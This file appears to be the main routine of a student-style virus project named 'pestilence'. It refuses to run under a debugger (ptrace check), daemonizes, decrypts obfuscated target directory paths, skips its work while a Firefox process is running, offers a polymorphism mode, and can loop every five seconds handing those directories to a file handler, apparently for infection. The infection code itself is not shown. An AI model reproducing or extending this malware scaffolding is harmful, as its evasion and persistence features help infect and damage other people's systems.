#include <ft_pestilence.h>


int main(int argc, char **argv)
{
    if(check_ptrace())
        return 1;
    struct stat stats;
    char        *path_test  = ",wns,wfpw";
    char        *path_test2 = ",wns,wfpw1";
    bool        is_rec = false;
    bool        watch = false;
    int         ret = 0;

    daemonize();

    if(argc > 1 && !ft_strcmp(argv[1], "-r"))
        is_rec = true;
    if(argc > 1 && !ft_strcmp(argv[1], "-w"))
        watch = true;
    if(argc > 1 && !ft_strcmp(argv[1], "-p"))
    {
        polymorphy();
        return 0;
    }
    do
    {
        if(!check_process_by_name("firefox-esr"))
        {
            char *str_path = NULL;
            str_path = str_decrypt(path_test);
            if(str_path && stat(str_path, &stats) == 0 && S_ISDIR(stats.st_mode))
            {
                ret = file_handler(str_path, is_rec);
            }
            if(str_path)
                free(str_path);
            str_path = NULL;
            str_path = str_decrypt(path_test2);
            if(str_path && stat(str_path, &stats) == 0 && S_ISDIR(stats.st_mode))
            {
                ret = file_handler(str_path, is_rec);
            }
            free(str_path);
        }
        sleep(5);
    } while(watch);
    return ret;
}